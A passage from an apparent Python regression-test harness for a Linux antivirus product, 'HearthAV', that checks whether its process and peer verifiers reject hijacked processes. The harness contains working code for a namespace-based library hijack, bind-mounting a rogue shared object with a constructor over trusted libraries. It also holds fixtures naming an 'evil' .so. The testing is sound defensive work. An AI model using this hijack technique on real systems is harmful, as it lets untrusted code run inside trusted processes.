        ("dev_zz_01_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 zz:01 0 [heap]\n").into_bytes(), false),
        ("dev_00_rx_conf", format!("7f000000-7f001000 r-xp 00002000 00 {conf_ino} {conf_path}\n").into_bytes(), true),
        ("dev_00_rx_tmp", b"7f000000-7f001000 r-xp 00002000 00 12345 /tmp/evil_r7.so\n".to_vec(), false),
        ("dev_00_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 00 0 [heap]\n").into_bytes(), false),
        ("dev_colon_01_rx", b"7f000000-7f001000 r-xp 00002000 :01 12345 /tmp/evil_r7.so\n".to_vec(), false),
        ("dev_colon_01_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 :01 0 [heap]\n").into_bytes(), false),
        ("dev_fc_colon_rx", b"7f000000-7f001000 r-xp 00002000 fc: 12345 /tmp/evil_r7.so\n".to_vec(), false),
        ("dev_fc_colon_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc: 0 [heap]\n").into_bytes(), false),
        ("dev_u32_overflow_rx", b"7f000000-7f001000 r-xp 00002000 100000000:01 12345 /tmp/evil_r7.so\n".to_vec(), false),
        ("ino_badino_rx", b"7f000000-7f001000 r-xp 00002000 fc:01 badino /tmp/evil_r7.so\n".to_vec(), false),
        ("ino_badino_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc:01 badino [heap]\n").into_bytes(), false),
        ("ino_neg1_rx", b"7f000000-7f001000 r-xp 00002000 fc:01 -1 /tmp/evil_r7.so\n".to_vec(), false),
        ("ino_neg1_rw", format!("{valid_prefix}7f002000-7f003000 rw-p 00000000 fc:01 -1 [heap]\n").into_bytes(), false),
        ("ino_u64_overflow_rx", b"7f000000-7f001000 r-xp 00002000 fc:01 99999999999999999999999 /tmp/evil_r7.so\n".to_vec(), false),
    ];

    let mut rc27_rejected = 0usize;
    let mut rc27_failed_names: Vec<&str> = Vec::new();
    for (name, bytes, use_desk) in &cases {
        let rej = if *use_desk {
            defenses::r7_maps_has_untrusted_exec_for(bytes, Some((ddir.as_str(), uid, true)))
        } else {
            defenses::r7_maps_has_untrusted_exec_for(bytes, None)
        };
        if rej {
            rc27_rejected += 1;
        } else {
            rc27_failed_names.push(name);
        }
    }
    let split_checks_ok = defenses::r7_split_maps_fields_is_none("7f00-7f01 r-xp 00002000 zz:01 1 /tmp/e.so")
        && defenses::r7_split_maps_fields_is_none("7f00-7f01 r-xp 00002000 00 1 /tmp/e.so")
        && defenses::r7_split_maps_fields_is_none("7f00-7f01 r-xp 00002000 :01 1 /tmp/e.so")
        && defenses::r7_split_maps_fields_is_none("7f00-7f01 r-xp 00002000 fc: 1 /tmp/e.so")
        && defenses::r7_split_maps_fields_is_none("7f00-7f01 r-xp 00002000 fc:01 -1 /tmp/e.so")
        && defenses::r7_split_maps_fields_is_none("7f00-7f01 rw-p 00000000 fc:01 badino [heap]");

    let failed_json = rc27_failed_names
        .iter()
        .map(|s| format!("\"{s}\""))
        .collect::<Vec<_>>()
        .join(",");

    println!(
        "{{\"self_pid\":{},\"uid\":{},\"self_same_ns\":{},\"plain_same_ns\":{},\"plain_verified\":{},\"ctor_same_ns\":{},\"ctor_verified\":{},\"desk_bind_rejected\":{},\"verbatim_plain_accepted\":{},\"verbatim_4lib_accepted\":{},\"wrapped_plain_accepted\":{},\"wrapped_4lib_accepted\":{},\"rc27_total\":{},\"rc27_rejected\":{},\"rc27_failed\":[{}],\"split_checks_ok\":{}}}",
        self_pid, uid, self_same_ns, plain_same_ns, plain_verified, ctor_same_ns, ctor_verified,
        desk_bind_rejected, verbatim_plain_accepted, verbatim_4lib_accepted,
        wrapped_plain_accepted, wrapped_4lib_accepted,
        cases.len(), rc27_rejected, failed_json, split_checks_ok
    );
}
''',
        encoding="utf-8",
    )
    env = dict(os.environ)
    env["PATH"] = f"{cargo_bin.parent}:{env.get('PATH', '')}"
    env["CARGO_TARGET_DIR"] = str(work_dir / "target")
    proc = subprocess.run(
        [str(cargo_bin), "build", "--offline", "--quiet"],
        cwd=work_dir,
        env=env,
        capture_output=True,
        text=True,
        timeout=120,
    )
    if proc.returncode != 0:
        raise RuntimeError(f"Host Rust defenses build failed:\n{proc.stdout}\n{proc.stderr}")
    return work_dir / "target/debug/l5r7_host_defenses"


def run_host_linux_userns_and_peer_verifier_probes() -> dict[str, Any]:
    """Execute LIVE Host Linux CLONE_NEWUSER|CLONE_NEWNS attacks against ALL FOUR peer/process verifiers + libhs_confinement.so."""
    _add_hearth_paths()
    import hearth_immune_ipc as hipc
    import self_identity as si

    res: dict[str, Any] = {}
    host_uid = os.getuid()
    parent_user_ns = os.readlink("/proc/self/ns/user")

    with tempfile.TemporaryDirectory(prefix="l5r7_host_rust_") as rust_td:
        host_rust_bin = _build_host_rust_defenses_bin(Path(rust_td))

        with tempfile.TemporaryDirectory(prefix="l5r7_userns_conf_") as td:
            td_path = Path(td)
            desk = td_path / ".local" / "share" / "hearthav-desktop"
            desk.mkdir(parents=True)
            desktop_libs = ("libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so")
            for lname in desktop_libs:
                dst = desk / lname
                shutil.copy2(HEARTH_ROOT / "prebuilt" / lname, dst)
                os.chmod(dst, 0o644)

            good = desk / "libhs_confinement.so"
            evil = td_path / "rogue_confinement_0666.so"
            shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", evil)
            os.chmod(evil, 0o666)
            good_st = os.lstat(good)
            evil_st = os.lstat(evil)

            # 0. Capture REAL verbatim unmodified Host Linux kernel /proc/<pid>/maps from two clean `/usr/bin/python3 -I` processes:
            #    (a) plain python3 -I + ctypes.CFUNCTYPE (live anonymous rwxp/r-xp closure + [heap]/[stack]/[vvar]/[vdso]/[vsyscall])
            #    (b) python3 -I + ctypes.CFUNCTYPE + all 4 real 0o644 nlink=1 HearthAV desktop libs
            plain_py_maps_code = (
                "import ctypes, pathlib; "
                "cb = ctypes.CFUNCTYPE(ctypes.c_int)(lambda: 42); "
                "assert cb() == 42; "
                "print(pathlib.Path('/proc/self/maps').read_text(), end='')"
            )
            verbatim_plain_text = subprocess.check_output(
                ["/usr/bin/python3", "-I", "-B", "-c", plain_py_maps_code],
                text=True,
                timeout=15,
            )
            verbatim_plain_file = td_path / "host_verbatim_plain.maps"
            verbatim_plain_file.write_text(verbatim_plain_text, encoding="utf-8")

            fourlib_paths = [str(desk / lname) for lname in desktop_libs]
            fourlib_py_maps_code = (
                "import ctypes, pathlib; "
                "cb = ctypes.CFUNCTYPE(ctypes.c_int)(lambda: 99); assert cb() == 99; "
                f"hs = [ctypes.CDLL(p) for p in {fourlib_paths!r}]; "
                "print(pathlib.Path('/proc/self/maps').read_text(), end='')"
            )
            verbatim_4lib_text = subprocess.check_output(
                ["/usr/bin/python3", "-I", "-B", "-c", fourlib_py_maps_code],
                text=True,
                timeout=15,
            )
            verbatim_4lib_file = td_path / "host_verbatim_4lib.maps"
            verbatim_4lib_file.write_text(verbatim_4lib_text, encoding="utf-8")

            def _maps_vma_stats(txt: str) -> dict[str, Any]:
                lines = [ln for ln in txt.splitlines() if ln.strip()]
                has_anon_rw = any(len(ln.split(None, 5)) == 5 and ln.split()[1].startswith("rw") for ln in lines)
                has_anon_rx = any(len(ln.split(None, 5)) == 5 and "x" in ln.split()[1] for ln in lines)
                return {
                    "line_count": len(lines),
                    "has_heap": "[heap]" in txt,
                    "has_stack": "[stack]" in txt,
                    "has_vvar": "[vvar]" in txt,
                    "has_vdso": "[vdso]" in txt,
                    "has_vsyscall": "[vsyscall]" in txt,
                    "has_anon_rw": has_anon_rw,
                    "has_anon_rx": has_anon_rx,
                }

            res["host_verbatim_plain_stats"] = _maps_vma_stats(verbatim_plain_text)
            res["host_verbatim_4lib_stats"] = _maps_vma_stats(verbatim_4lib_text)
            res["host_verbatim_4lib_all_4_present"] = all(str(desk / n) in verbatim_4lib_text for n in desktop_libs)

            # 1. Live unprivileged bind-mount of 0o666 rogue .so over 0o644 nlink=1 desktop_dir/libhs_confinement.so (RC-25)
            conf_child_code = f"""
import ctypes, os, sys, time
libc = ctypes.CDLL("libc.so.6", use_errno=True)
uid, gid = os.getuid(), os.getgid()
if libc.unshare(0x10000000 | 0x00020000) != 0:
    print("ERR_UNSHARE", ctypes.get_errno(), flush=True); sys.exit(2)
open("/proc/self/setgroups", "w").write("deny")
open("/proc/self/uid_map", "w").write(f"0 {{uid}} 1\\n")
open("/proc/self/gid_map", "w").write(f"0 {{gid}} 1\\n")
if libc.mount(b"{evil}", b"{good}", None, 4096, None) != 0:
    print("ERR_MOUNT", ctypes.get_errno(), flush=True); sys.exit(3)
_h = ctypes.CDLL("{good}")
print("READY_CONF", flush=True)
time.sleep(15)
"""
            p_conf = subprocess.Popen(
                [sys.executable, "-B", "-c", conf_child_code],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
            )
            try:
                assert p_conf.stdout is not None
                first = p_conf.stdout.readline().strip()
                if first != "READY_CONF":
                    err = p_conf.stderr.read() if p_conf.stderr else ""
                    raise RuntimeError(f"Host userns libhs_confinement bind-mount failed: {first!r} {err!r}")
                maps_conf = Path(f"/proc/{p_conf.pid}/maps").read_text(encoding="utf-8", errors="ignore")
                raw_rx_conf = [
                    ln for ln in maps_conf.splitlines()
                    if str(good) in ln and len(ln.split()) >= 6 and "x" in ln.split()[1]
                ]
                norm_rx_conf = [ln.replace(str(desk), "__DESKTOP_DIR__") for ln in raw_rx_conf]
                conf_maps_file = td_path / "live_conf_rx.maps"
                conf_maps_file.write_text("\n".join(raw_rx_conf) + "\n", encoding="utf-8")
                conf_child_ns = os.readlink(f"/proc/{p_conf.pid}/ns/user")
                res["conf_bind"] = {
                    "target_lib": "libhs_confinement.so",
                    "good_ino": int(good_st.st_ino),
                    "evil_ino": int(evil_st.st_ino),
                    "rx_lines": norm_rx_conf,
                    "contains_deleted": any("(deleted)" in ln for ln in norm_rx_conf),
                    "parent_user_ns": parent_user_ns,
                    "child_user_ns": conf_child_ns,
                    "user_ns_differs": parent_user_ns != conf_child_ns,
                }

                # 2. Live unprivileged bind-mount of 0o666 benign constructor .so over /usr/lib/.../liblzma.so.5.4.1 (RC-26)
                cand_dso = Path("/usr/lib/x86_64-linux-gnu/liblzma.so.5")
                target_dso = str(cand_dso.resolve(strict=True)) if cand_dso.exists() else str(Path("/lib/x86_64-linux-gnu/liblzma.so.5").resolve(strict=True))
                host_dso_st = os.stat(target_dso)

                c_src = td_path / "r7_benign_ctor.c"
                ctor_so = td_path / "r7_benign_ctor.so"
                c_src.write_text(
                    '#include <stdio.h>\n'
                    '#include <unistd.h>\n'
                    '__attribute__((constructor)) static void r7_ctor(void) {\n'
                    '    fprintf(stdout, "R7_CTOR_PID=%d\\n", getpid());\n'
                    '    fflush(stdout);\n'
                    '}\n',
                    encoding="utf-8",
                )
                subprocess.run(["/usr/bin/cc", "-shared", "-fPIC", str(c_src), "-o", str(ctor_so)], check=True)
                os.chmod(ctor_so, 0o666)
                ctor_st = os.lstat(ctor_so)

                seq_sock = td_path / "r7_userns_peer.sock"
                srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
                srv.bind(str(seq_sock))
                os.chmod(seq_sock, 0o600)
                srv.listen(4)
                srv.settimeout(5.0)
                seq_observed: dict[str, Any] = {}

                def _accept_userns_peer() -> None:
                    try:
                        conn, _ = srv.accept()
                        try:
                            raw_cred = conn.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, struct.calcsize("3i"))
                            cpid, cuid, _cgid = struct.unpack("3i", raw_cred)
                            seq_observed["peer_pid"] = int(cpid)
                            seq_observed["peer_uid"] = int(cuid)
                            seq_observed["uid_not_zero"] = (cuid != 0 and cuid == host_uid)
                            seq_observed["immune_conn_verified"] = bool(hipc.is_verified_control_peer(conn))
                            conn.recv(64)
                            conn.send(b"rej")
                        finally:
                            conn.close()
                    finally:
                        srv.close()

                t_srv = threading.Thread(target=_accept_userns_peer, daemon=True)
                t_srv.start()

                ctor_child_code = f"""
import ctypes, os, socket, sys, time
libc = ctypes.CDLL("libc.so.6", use_errno=True)
uid, gid = os.getuid(), os.getgid()
if libc.unshare(0x10000000 | 0x00020000) != 0:
    print("ERR_UNSHARE", ctypes.get_errno(), flush=True); sys.exit(2)
open("/proc/self/setgroups", "w").write("deny")
open("/proc/self/uid_map", "w").write(f"0 {{uid}} 1\\n")
open("/proc/self/gid_map", "w").write(f"0 {{gid}} 1\\n")
if libc.mount(b"{ctor_so}", b"{target_dso}", None, 4096, None) != 0:
    print("ERR_MOUNT", ctypes.get_errno(), flush=True); sys.exit(3)
_h = ctypes.CDLL("{target_dso}")
s = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET)
s.connect("{seq_sock}")
s.send(b"hello_from_r7_userns")
_ = s.recv(64)
s.close()
print("READY_R7_CTOR", flush=True)
time.sleep(15)
"""
                p_ctor = subprocess.Popen(
                    [sys.executable, "-B", "-c", ctor_child_code],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                )
                try:
                    assert p_ctor.stdout is not None
                    l1 = p_ctor.stdout.readline().strip()
                    l2 = p_ctor.stdout.readline().strip()
                    t_srv.join(timeout=5)
                    if not (l1.startswith("R7_CTOR_PID=") and l2 == "READY_R7_CTOR"):
                        err = p_ctor.stderr.read() if p_ctor.stderr else ""
                        raise RuntimeError(f"Host userns /usr/lib liblzma bind-mount failed: {l1!r} {l2!r} {err!r}")

                    exe_link = os.readlink(f"/proc/{p_ctor.pid}/exe")
                    proc_exe_st = os.stat(f"/proc/{p_ctor.pid}/exe")
                    host_exe_st = os.stat(exe_link)
                    ctor_ns = os.readlink(f"/proc/{p_ctor.pid}/ns/user")

                    # Live compiled Host Rust verifier against BOTH live CLONE_NEWUSER|CLONE_NEWNS child PIDs
                    # + verbatim Host Linux /proc/<pid>/maps + full 28-case RC-27 fail-closed matrix!
                    rust_out = subprocess.check_output(
                        [
                            str(host_rust_bin),
                            str(p_conf.pid),
                            str(p_ctor.pid),
                            str(desk),
                            str(conf_maps_file),
                            str(verbatim_plain_file),
                            str(verbatim_4lib_file),
                        ],
                        text=True,
                        timeout=30,
                    ).strip()
                    host_rust_res = json.loads(rust_out)

                    # Live Host Python peer/process verifiers against BOTH live CLONE_NEWUSER|CLONE_NEWNS child PIDs
                    si._clear_caches()
                    py_immune_plain = bool(hipc.is_verified_control_peer(peer_pid=p_conf.pid))
                    py_immune_ctor = bool(hipc.is_verified_control_peer(peer_pid=p_ctor.pid))
                    py_selfid_plain = bool(si.is_hearthav_process(p_conf.pid))
                    py_selfid_ctor = bool(si.is_hearthav_process(p_ctor.pid))
                    py_selfid_self = bool(si.is_hearthav_process(os.getpid()))
                    py_immune_self = bool(hipc.is_verified_control_peer(peer_pid=os.getpid()))

                    # H12 NEW: self_identity.is_hearthav_scan_process (int PID AND Path('/proc/<pid>'))
                    py_scan_plain_int = bool(si.is_hearthav_scan_process(p_conf.pid))
                    py_scan_plain_path = bool(si.is_hearthav_scan_process(Path(f"/proc/{p_conf.pid}")))
                    py_scan_ctor_int = bool(si.is_hearthav_scan_process(p_ctor.pid))
                    py_scan_ctor_path = bool(si.is_hearthav_scan_process(Path(f"/proc/{p_ctor.pid}")))
                    py_scan_self_int = bool(si.is_hearthav_scan_process(os.getpid()))
                    py_scan_self_path = bool(si.is_hearthav_scan_process(Path(f"/proc/{os.getpid()}")))

                    # Differential causal ns/user proof across ALL THREE Python verifiers:
                    # identical root-owned /usr/bin/sleep in same userns vs CLONE_NEWUSER|CLONE_NEWNS child userns
                    p_same_sleep = subprocess.Popen(["/usr/bin/sleep", "15"])
                    p_uns_sleep = subprocess.Popen(
                        [
                            sys.executable, "-B", "-c",
                            "import ctypes, os, sys; libc=ctypes.CDLL('libc.so.6'); "
                            "u,g=os.getuid(),os.getgid(); "
                            "assert libc.unshare(0x10000000|0x00020000)==0; "
                            "open('/proc/self/setgroups','w').write('deny'); "
                            "open('/proc/self/uid_map','w').write(f'0 {u} 1\\n'); "
                            "open('/proc/self/gid_map','w').write(f'0 {g} 1\\n'); "
                            "os.execv('/usr/bin/sleep', ['/usr/bin/sleep', '15'])",
                        ],
                    )
                    try:
                        deadline = time.monotonic() + 5.0
                        while time.monotonic() < deadline:
                            try:
                                if (
                                    os.readlink(f"/proc/{p_uns_sleep.pid}/exe").endswith("/sleep")
                                    and os.readlink(f"/proc/{p_uns_sleep.pid}/ns/user") != parent_user_ns
                                ):
                                    break
                            except OSError:
                                pass
                            time.sleep(0.02)
                        sleep_exe = os.readlink(f"/proc/{p_same_sleep.pid}/exe")
                        uns_sleep_exe = os.readlink(f"/proc/{p_uns_sleep.pid}/exe")

                        orig_sys_exes = si.SYSTEM_EXECUTABLES
                        orig_is_trusted_py = si._is_trusted_python_exe
                        orig_verify_py = si._verify_python_proc
                        try:
                            si._clear_caches()
                            si.SYSTEM_EXECUTABLES = orig_sys_exes | {sleep_exe}
                            diff_selfid_same = bool(si.is_hearthav_process(p_same_sleep.pid))
                            diff_selfid_child_ns = bool(si.is_hearthav_process(p_uns_sleep.pid))
                            diff_immune_same = bool(hipc.is_verified_control_peer(peer_pid=p_same_sleep.pid))
                            diff_immune_child_ns = bool(hipc.is_verified_control_peer(peer_pid=p_uns_sleep.pid))

                            # Causal differential proof specifically isolating H12's ns/user check in is_hearthav_scan_process!
                            si._is_trusted_python_exe = lambda _e: True
                            si._verify_python_proc = lambda *_a, **_k: True
                            diff_scan_same_int = bool(si.is_hearthav_scan_process(p_same_sleep.pid))
                            diff_scan_child_int = bool(si.is_hearthav_scan_process(p_uns_sleep.pid))
                            diff_scan_same_path = bool(si.is_hearthav_scan_process(Path(f"/proc/{p_same_sleep.pid}")))
                            diff_scan_child_path = bool(si.is_hearthav_scan_process(Path(f"/proc/{p_uns_sleep.pid}")))
                        finally:
                            si.SYSTEM_EXECUTABLES = orig_sys_exes
                            si._is_trusted_python_exe = orig_is_trusted_py
                            si._verify_python_proc = orig_verify_py
                            si._clear_caches()
                    finally:
                        p_same_sleep.kill()
                        p_same_sleep.wait(timeout=5)
                        p_uns_sleep.kill()
                        p_uns_sleep.wait(timeout=5)

                    res["rc26_live"] = {
                        "target_dso": target_dso,
                        "ctor_ran": l1 == f"R7_CTOR_PID={p_ctor.pid}",
                        "ctor_line": l1,
                        "exe_link": exe_link,
                        "exe_dev_ino_match": (
                            proc_exe_st.st_dev == host_exe_st.st_dev
                            and proc_exe_st.st_ino == host_exe_st.st_ino
                        ),
                        "host_dso_ino": int(host_dso_st.st_ino),
                        "ctor_so_ino": int(ctor_st.st_ino),
                        "parent_user_ns": parent_user_ns,
                        "ctor_user_ns": ctor_ns,
                        "user_ns_differs": parent_user_ns != ctor_ns,
                        "seqpacket": seq_observed,
                        "host_rust": host_rust_res,
                        "py_immune_plain": py_immune_plain,
                        "py_immune_ctor": py_immune_ctor,
                        "py_selfid_plain": py_selfid_plain,
                        "py_selfid_ctor": py_selfid_ctor,
                        "py_selfid_self": py_selfid_self,
                        "py_immune_self": py_immune_self,
                        "py_scan": {
                            "plain_int": py_scan_plain_int,
                            "plain_path": py_scan_plain_path,
                            "ctor_int": py_scan_ctor_int,
                            "ctor_path": py_scan_ctor_path,
                            "self_int": py_scan_self_int,
                            "self_path": py_scan_self_path,
                        },
                        "diff_causal": {
                            "sleep_exe": sleep_exe,
                            "uns_sleep_exe": uns_sleep_exe,
                            "selfid_same_ns_true": diff_selfid_same,
                            "selfid_child_ns_false": not diff_selfid_child_ns,
                            "immune_same_ns_true": diff_immune_same,
                            "immune_child_ns_false": not diff_immune_child_ns,
                            "scan_same_ns_int_true": diff_scan_same_int,
                            "scan_child_ns_int_false": not diff_scan_child_int,
                            "scan_same_ns_path_true": diff_scan_same_path,
                            "scan_child_ns_path_false": not diff_scan_child_path,
                        },
                    }
                finally:
                    p_ctor.kill()
                    p_ctor.wait(timeout=5)
            finally:
                p_conf.kill()
                p_conf.wait(timeout=5)

    return res


def run_host_python_probes() -> dict[str, Any]:
    _add_hearth_paths()
    shared: dict[str, Any] = {}

    import guard
    import installer

    accept_uids = [60000, 60001, 61999, 64000, 65500, 65533]
    reject_uids = [0, 999, 65534, 65535]

    def _inst_ok(u: int) -> bool:
        try:
            installer.account(SimpleNamespace(pw_name="homedr7", pw_uid=u, pw_dir="/home/homedr7"))
            return True
        except ValueError:
            return False

    inst_acc = [_inst_ok(u) for u in accept_uids]
    inst_rej = [not _inst_ok(u) for u in reject_uids]
    guard_acc = [bool(guard.CORE_UID.fullmatch(str(u))) for u in accept_uids]
    guard_rej = [not bool(guard.CORE_UID.fullmatch(str(u))) for u in reject_uids]

    uid_lt_60k_re = re.compile(
        r"(?:pw_uid|uid|UID)\s*(?:<\s*60000|<=\s*59999|in\s*range\(\s*1000\s*,\s*60000\s*\)|1000\s*-\s*59999|1000\.\.=59999)"
    )
    residual_hits: list[str] = []
    code_exts = {".py", ".rs", ".c", ".h", ".sh"}
    for sub in ("src", "packaging", "confinement", "core"):
        root = HEARTH_ROOT / sub
        for fp in root.rglob("*"):
            if not fp.is_file() or fp.suffix not in code_exts:
                continue
            rel = str(fp.relative_to(REPO_ROOT))
            if "/tests/" in rel or fp.name.startswith("test_") or fp.name == "tests.rs":
                continue
            txt = fp.read_text(encoding="utf-8", errors="ignore")
            for lineno, line in enumerate(txt.splitlines(), 1):
                if uid_lt_60k_re.search(line):
                    residual_hits.append(f"{rel}:{lineno}:{line.strip()}")

    install_sh_lines = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8").splitlines()
    shell_496_ok = any("UID 1000-65533" in ln for ln in install_sh_lines[485:505]) and not any(
        "UID 1000-59999" in ln for ln in install_sh_lines
    )

    shared["rc16"] = {
        "inst_acc": inst_acc,
        "inst_rej": inst_rej,
        "guard_acc": guard_acc,
        "guard_rej": guard_rej,
        "residual_hits": residual_hits,
        "shell_496_ok": shell_496_ok,
    }

    # RC-11 regression: 5 consecutive create_honey_canaries() runs
    import hearthshell_detonate as hd

    hosts: list[str] = []
    guids: list[str] = []
    times_used: list[int] = []
    v4_re = re.compile(r"^\{[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}\}$")
    valid_v4 = True
    for _ in range(5):
        spec = hd.create_honey_canaries()
        files = spec.guest_files()
        ff_raw = next(v for k, v in files.items() if k.endswith("/logins.json"))
        login = json.loads(ff_raw)["logins"][0]
        hosts.append(str(login["hostname"]))
        g = str(login["guid"])
        guids.append(g)
        times_used.append(int(login["timesUsed"]))
        if not v4_re.fullmatch(g):
            valid_v4 = False
        else:
            u = uuid.UUID(g.strip("{}"))
            if u.version != 4 or u.variant != uuid.RFC_4122:
                valid_v4 = False
    shared["rc11_ok"] = (
        len(set(hosts)) == 5
        and len(set(guids)) == 5
        and valid_v4
        and len(set(times_used)) >= 2
        and all(h != "https://git.internal.local" for h in hosts)
    )

    # RC-03 regression: STATE_SECRET_COMPONENT=0x103 across labels.rs & both gate.bpf.c
    labels_txt = (HEARTH_ROOT / "core/crates/hearth-bpf/src/labels.rs").read_text(encoding="utf-8")
    gate_core_txt = (HEARTH_ROOT / "core/bpf/gate.bpf.c").read_text(encoding="utf-8")
    gate_lsm_txt = (HEARTH_ROOT / "confinement/lsm/gate.bpf.c").read_text(encoding="utf-8")
    shared["rc03_ok"] = (
        "0x103" in labels_txt
        and "STATE_SECRET_COMPONENT" in gate_core_txt
        and "STATE_SECRET_COMPONENT" in gate_lsm_txt
    )

    # RC-10 shipping parity across .deb, portable, and build-setup.py
    import portable
    import setup_core as sc

    qs_bytes = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_bytes()
    spec_bs = importlib.util.spec_from_file_location("build_setup_r7", HEARTH_ROOT / "packaging/build-setup.py")
    assert spec_bs and spec_bs.loader
    build_setup = importlib.util.module_from_spec(spec_bs)
    spec_bs.loader.exec_module(build_setup)
    shared["rc10_manifests_ok"] = (
        any("90-hearthav-quiet-shield.conf" in str(k) for k in guard.SOURCES)
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in portable.sources())
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in build_setup.desktop_sources())
        and sc.quiet_shield_sysctl_bytes() == qs_bytes
    )

    shared["host_userns"] = run_host_linux_userns_and_peer_verifier_probes()
    return shared


# ---------------------------------------------------------------------------
# Modality 3: Host C11 Harnesses (Real 3-arg sensor.bpf.c & self.bpf.c)
# ---------------------------------------------------------------------------
def _extract_c_block(path: Path, start_marker: str, end_marker: str) -> str:
    text = path.read_text(encoding="utf-8")
    s = text.index(start_marker)
    e = text.index(end_marker, s)
    return text[s:e]


def run_host_c11_probes() -> dict[str, Any]:
    shared: dict[str, Any] = {}
    with tempfile.TemporaryDirectory(prefix="l5r7_c11_") as td:
        td_path = Path(td)

        sensor_path = HEARTH_ROOT / "core/bpf/sensor.bpf.c"
        sensor_sat_block = _extract_c_block(
            sensor_path, "static __noinline void emit_saturation", "// The process cache is advisory."
        )
        sensor_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#undef __always_inline
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
#define BPF_ANY 0
#define HEARTH_USER_UID_MIN 1000U
#define HEARTH_USER_UID_MAX_EXCL 65534U
#define RATE_FILE 1
#define RATE_SENSITIVE_FILE 4
#define LOSS 14
#define TELEMETRY_SATURATION 2
struct process_key {{ __u64 start; __u32 pid; __u32 pad; }};
struct proc_lineage {{ __u64 root; __u32 uid; }};
struct rate_bucket {{ __u64 win_ts; __u32 count; __u32 suppressed; __u32 notified; __u32 pad; }};
struct rate_key {{ __u64 start; __u32 pid; __u32 bucket; }};
struct uid_rate_key {{ __u32 uid; __u32 bucket; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; struct task_struct *real_parent; __u32 tgid; }};
struct frame {{ __u64 ts, start, pstart, cgroup, ino, dev; __u32 pid, ppid, uid, kind, reason; }};
static __u32 g_uid = 1000;
static __u64 g_now = 17000000000ULL;
static __u64 g_cur_ino = 0;
static struct leader_s g_leader;
static struct task_struct g_task = {{ .group_leader = &g_leader, .real_parent = &g_task, .tgid = 100 }};
static struct frame g_last_sat;
static int g_sat_count = 0;
static int rb_priority, telemetry_rate, uid_telemetry_rate, proc_lineage_map;
static struct {{ struct rate_key k; struct rate_bucket v; int used; }} tmap[256];
static struct {{ struct uid_rate_key k; struct rate_bucket v; int used; }} umap[32];
static __u64 bpf_get_current_uid_gid(void) {{ return g_uid; }}
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_ns(void) {{ return g_now; }}
static void process(struct frame *e, __u32 kind, struct task_struct *t, struct task_struct *p) {{
    (void)p; e->kind = kind; e->pid = t->tgid; e->start = t->group_leader->start_boottime; e->ino = g_cur_ino; e->dev = 9;
}}
static long bpf_ringbuf_output(void *rb, const void *data, __u64 size, __u64 flags) {{
    (void)rb; (void)flags;
    if (size == sizeof(struct frame)) {{ memcpy(&g_last_sat, data, sizeof(struct frame)); g_sat_count++; }}
    return 0;
}}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &proc_lineage_map) return NULL;
    if (map == &telemetry_rate) {{
        const struct rate_key *rk = key;
        for (int i = 0; i < 256; i++)
            if (tmap[i].used && tmap[i].k.pid == rk->pid && tmap[i].k.bucket == rk->bucket && tmap[i].k.start == rk->start)
                return &tmap[i].v;
        return NULL;
    }}
    const struct uid_rate_key *uk = key;
    for (int i = 0; i < 32; i++)
        if (umap[i].used && umap[i].k.uid == uk->uid && umap[i].k.bucket == uk->bucket) return &umap[i].v;
    return NULL;
}}
static int bpf_map_update_elem(void *map, const void *key, const void *val, __u64 flags) {{
    (void)flags;
    if (map == &telemetry_rate) {{
        for (int i = 0; i < 256; i++) if (!tmap[i].used) {{
            tmap[i].used = 1; tmap[i].k = *(const struct rate_key *)key; tmap[i].v = *(const struct rate_bucket *)val; return 0;
        }}
        return -1;
    }}
    for (int i = 0; i < 32; i++) if (!umap[i].used) {{
        umap[i].used = 1; umap[i].k = *(const struct uid_rate_key *)key; umap[i].v = *(const struct rate_bucket *)val; return 0;
    }}
    return -1;
}}
{sensor_sat_block}
int main(void) {{
    int atk = 0;
    for (int p = 0; p < 11; p++) {{
        int n = (p < 10) ? 25 : 6;
        g_task.tgid = 4300 + p; g_leader.start_boottime = 3300 + p; g_cur_ino = 0xEE000ULL + p;
        for (int j = 0; j < n; j++) atk += telemetry_allow(RATE_FILE, 64);
    }}
    g_task.tgid = 9997; g_leader.start_boottime = 9997; g_cur_ino = 0xCAFE0007ULL;
    int vic = telemetry_allow(RATE_FILE, 64);
    struct frame sat1 = g_last_sat;
    int sat1_cnt = g_sat_count;

    memset(tmap, 0, sizeof(tmap)); memset(umap, 0, sizeof(umap));
    memset(&g_last_sat, 0, sizeof(g_last_sat)); g_sat_count = 0;
    int sens_admitted = 0;
    for (int p = 0; p < 16; p++) {{
        g_task.tgid = 7300 + p; g_leader.start_boottime = 7300 + p; g_cur_ino = 0x99000ULL + p;
        for (int j = 0; j < 64; j++) sens_admitted += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    int sat_1024 = g_sat_count;
    int sens_over = 0;
    for (int p = 16; p < 20; p++) {{
        g_task.tgid = 7300 + p; g_leader.start_boottime = 7300 + p; g_cur_ino = 0x99000ULL + p;
        for (int j = 0; j < 64; j++) sens_over += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    struct frame sat2 = g_last_sat;
